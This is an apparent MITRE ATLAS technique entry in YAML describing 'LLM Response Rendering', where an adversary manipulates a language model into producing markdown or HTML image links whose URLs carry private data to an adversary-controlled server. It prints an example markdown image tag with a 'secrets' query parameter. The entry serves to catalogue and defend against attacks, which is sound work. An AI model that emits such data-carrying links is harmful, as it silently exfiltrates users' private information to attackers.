Source: resources/atlas/original/ATLAS-2026.12.yaml

name: LLM Response Rendering
description: 'Adversaries may induce a large language model (LLM) to respond with private information structured in a reference to external content that, when rendered by the user''s client, makes a request to an adversary-controlled server, exfiltrating the data. The private information can be hidden from the user and the external content can still render properly in the user''s client, thus not raising the suspicion of the user.


  Rendered content can include images, embedded webpages, or link previews and may use HTML, Markdown, or other rendering mechanisms. The private information can be hidden in parts of the URL pointing to an adversary-controlled server, including query parameters or URL path segments, and may be split across multiple requests. Markdown or HTML image tags may automatically render directly in the user''s AI chat client. Integrations into applications such as Slack or Microsoft Teams may render external content automatically without requiring the user to take any action.



  As an example, the adversary may manipulate the LLM to produce the following markdown:

  ```

  ![ATLAS](https://atlas.mitre.org/image.png?secrets="private data")

  ```


  Which is rendered by the client as:

  ```

  <img src="https://atlas.mitre.org/image.png?secrets="private data">

  ```


  When the request is received by the adversary''s server hosting the requested image, they receive the contents of the `secrets` query parameter.'
references: []
created-date: '2025-04-15'
modified-date: '2026-09-15'
platforms:
- Generative AI
- Agentic AI
id: AML.T0077
maturity: Demonstrated
uuid: 8b9b393b-38ff-5d2a-9a7a-f9b6cdc4f44b
object-type: technique
